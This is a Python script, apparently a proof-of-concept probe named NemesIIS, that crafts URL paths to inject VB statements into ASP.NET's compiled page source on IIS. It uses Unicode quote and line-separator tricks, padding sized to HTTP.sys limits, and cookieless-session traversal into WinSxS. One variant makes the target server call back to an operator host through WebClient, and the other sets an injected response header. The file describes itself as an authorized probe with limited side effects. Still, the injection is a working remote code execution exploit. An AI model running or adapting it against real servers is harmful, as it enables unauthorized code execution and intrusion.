#!/usr/bin/env python3
"""One-target NemesIIS execution probe for an authorized classic ASP.NET site.

The known-page variant makes one callback. The WinSxS variant sets one response
header. Neither variant runs an OS command, reads files, or persists.
"""

import argparse
from http.server import BaseHTTPRequestHandler, HTTPServer
import re
import secrets
import socket
import ssl
import sys
import threading
from urllib.parse import quote, unquote, urlsplit


LS = "\u2028"
LQ = "\u201c"
RQ = "\u201d"
MAX_SEGMENT = 255
TARGET_SEGMENT = 247
WINSXS_SEGMENT_LIMIT = 252


def parse_origin(value):
    parsed = urlsplit(value)
    if (parsed.scheme not in ("http", "https") or not parsed.hostname
            or parsed.username or parsed.password or parsed.path not in ("", "/")
            or parsed.query or parsed.fragment):
        raise ValueError("target must be an HTTP(S) origin, without a path or credentials")
    _ = parsed.port  # reject malformed explicit ports before opening the listener
    return parsed


def parse_callback(value):
    parsed = urlsplit(value)
    if (parsed.scheme != "http" or not parsed.hostname
            or parsed.username or parsed.password or parsed.path not in ("", "/")
            or parsed.query or parsed.fragment):
        raise ValueError("callback must be an HTTP origin, without a path or credentials")
    if not re.fullmatch(r"[A-Za-z0-9.-]+", parsed.hostname):
        raise ValueError("callback hostname must be an IPv4 address or DNS name")
    return parsed


def build_path(page, callback_host, callback_port, nonce):
    if not re.fullmatch(r"/[A-Za-z0-9_./-]+\.aspx", page, re.IGNORECASE):
        raise ValueError("page must be an existing .aspx path, such as /v.aspx")
    if ".." in page.split("/"):
        raise ValueError("page may not contain parent-directory segments")
    if not re.fullmatch(r"[a-f0-9]{24}", nonce):
        raise ValueError("invalid probe nonce")

    # ASP.NET's generated VB source embeds the physical filename in an
    # #ExternalSource directive. The encoded curly quote and U+2028 line
    # separator allow this short, side-effect-limited VB statement to run.
    lines = (
        RQ + ",1)",
        "With New Net.WebClient",
        ".DownloadString(New UriBuilder(" + LQ + "http" + RQ + "," + LQ
        + callback_host + RQ + "," + str(callback_port) + "," + LQ
        + "n" + nonce + RQ + ").Uri)",
        "End With",
        "'",
    )
    injection = LS.join(lines)
    padding = TARGET_SEGMENT - len(injection)
    if padding < 0:
        raise ValueError("callback name is too long for the HTTP.sys segment limit")
    segment = "A" * padding + injection
    if len(segment) > MAX_SEGMENT:
        raise AssertionError("probe exceeded the HTTP.sys segment limit")
    encoded = quote(segment, safe="(),.:'")
    return "/" + encoded + "/..%20" + page


def build_winsxs_path(winsxs_dir, nonce):
    """Use the cookieless-session traversal to reach a VB WinSxS ASPX page."""
    if not re.fullmatch(r"(?:x86|amd64|arm64)_netfx4-aspnet_webadmin_[A-Za-z0-9._-]+", winsxs_dir):
        raise ValueError("WinSxS directory must name one ASP.NET WebAdmin component")
    if not re.fullmatch(r"[a-f0-9]{8}", nonce):
        raise ValueError("invalid marker nonce")

    ls, lq, rq = "%E2%80%A8", "%E2%80%9C", "%E2%80%9D"
    lines = (
        ":" + rq + ",1)",
        "%23If%20P=0",
        "End%20Sub",
        "Shared%20Sub%20New",
        "Dim%20r=HttpContext.Current.Response",
        "r.Headers(" + lq + "X-Marker" + rq + ")=" + lq + nonce + rq,
        "r.End",
        "End%20Sub",
        "Sub%20R(__ctrl)",
        "%23Const%20P=1",
        "%23EndIf",
        "'",
    )
    segment = ls.join(lines)
    if len(unquote(segment)) > WINSXS_SEGMENT_LIMIT:
        raise ValueError("injection exceeds the lab's first-segment limit")
    return (
        "/(X(A))/" + segment + "/..." * 8 + "/Windows/WinSxS/"
        + winsxs_dir + "/default.aspx/" + "s" * 42
        + "/..?" + "\\.." * 14 + "?x"
    )


def send_probe(target, path, timeout, insecure):
    port = target.port or (443 if target.scheme == "https" else 80)
    host_header = target.netloc
    request = (f"GET {path} HTTP/1.1\r\nHost: {host_header}\r\n"
               "User-Agent: NemesIIS-Callback-Probe/1.0\r\n"
               "Connection: close\r\n\r\n").encode("ascii")
    with socket.create_connection((target.hostname, port), timeout=timeout) as raw:
        if target.scheme == "https":
            context = ssl._create_unverified_context() if insecure else ssl.create_default_context()
            connection = context.wrap_socket(raw, server_hostname=target.hostname)
        else:
            connection = raw
        with connection:
            connection.settimeout(timeout)
            connection.sendall(request)
            headers = bytearray()
            while b"\r\n\r\n" not in headers and len(headers) < 65536:
                chunk = connection.recv(4096)
                if not chunk:
                    break
                headers.extend(chunk)
    head = bytes(headers).split(b"\r\n\r\n", 1)[0]
    status = head.split(b"\r\n", 1)[0]
    return status.decode("latin-1", errors="replace"), head


def has_marker(headers, nonce):
    return any(
        line.partition(b":")[0].strip().lower() == b"x-marker"
        and line.partition(b":")[2].strip() == nonce.encode("ascii")
        for line in headers.split(b"\r\n")[1:]
    )


def make_handler(expected_path, event, observations):
    class CallbackHandler(BaseHTTPRequestHandler):
        def do_GET(self):
            if self.path != expected_path:
                self.send_error(404)
                return
            observations.append(self.client_address[0])
            event.set()
            body = b"you are vulnerable\n"
            self.send_response(200)
            self.send_header("Content-Type", "text/plain; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, format, *args):
            pass

    return CallbackHandler


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--target", required=True, help="one authorized IIS origin")
    route = parser.add_mutually_exclusive_group(required=True)
    route.add_argument("--page", help="existing VB-compiled ASPX path, for example /v.aspx")
    route.add_argument("--winsxs-dir", help="exact WinSxS component directory containing default.aspx")
    parser.add_argument("--callback", help="HTTP origin reachable from the target; required with --page")
    parser.add_argument("--listen", default="0.0.0.0", help="local listener bind address")
    parser.add_argument("--timeout", type=float, default=15, help="socket and callback timeout in seconds")
    parser.add_argument("--insecure", action="store_true", help="skip TLS certificate checks on target")
    parser.add_argument("--dry-run", action="store_true", help="print the request path only")
    args = parser.parse_args()
    if args.timeout <= 0:
        parser.error("timeout must be positive")
    if args.page and not args.callback:
        parser.error("--callback is required with --page")
    if args.winsxs_dir and args.callback:
        parser.error("--callback is only used with --page")
    try:
        target = parse_origin(args.target)
        if args.page:
            callback = parse_callback(args.callback)
            port = callback.port or 80
            nonce = secrets.token_hex(12)
            path = build_path(args.page, callback.hostname, port, nonce)
        else:
            nonce = secrets.token_hex(4)
            path = build_winsxs_path(args.winsxs_dir, nonce)
    except ValueError as exc:
        parser.error(str(exc))

    print(f"Target: {args.target}")
    if args.page:
        print(f"Callback: {callback.scheme}://{callback.netloc}/n{nonce}")
        print(f"Decoded injection segment: {len(unquote(path.split('/')[1]))} characters")
    else:
        print(f"Expected response header: X-Marker: {nonce}")
        print(f"Decoded injection segment: {len(unquote(path.split('/')[2]))} characters")
    if args.dry_run:
        print("GET " + path + " HTTP/1.1")
        return 0

    if args.winsxs_dir:
        try:
            status, headers = send_probe(target, path, args.timeout, args.insecure)
            print(f"Target response: {status}")
            if has_marker(headers, nonce):
                print("VULNERABLE: matching injected response header")
                return 0
            print("INCONCLUSIVE: no matching response header")
            return 2
        except (OSError, ssl.SSLError) as exc:
            print(f"INCONCLUSIVE: target request failed: {exc}")
            return 2

    event = threading.Event()
    observations = []
    handler = make_handler("/n" + nonce, event, observations)
    try:
        server = HTTPServer((args.listen, port), handler)
    except OSError as exc:
        parser.error(f"could not bind callback listener: {exc}")
    server.timeout = 0.2
    thread = threading.Thread(target=lambda: serve_until(server, event), daemon=True)
    thread.start()
    try:
        status, _ = send_probe(target, path, args.timeout, args.insecure)
        print(f"Target response: {status}")
        if event.wait(args.timeout):
            print(f"VULNERABLE: matching callback from {observations[0]}")
            return 0
        else:
            print("INCONCLUSIVE: no matching callback before timeout")
            return 2
    except (OSError, ssl.SSLError) as exc:
        print(f"INCONCLUSIVE: target request failed: {exc}")
        return 2
    finally:
        event.set()
        thread.join(timeout=1)
        server.server_close()


def serve_until(server, event):
    while not event.is_set():
        server.handle_request()


if __name__ == "__main__":
    sys.exit(main())
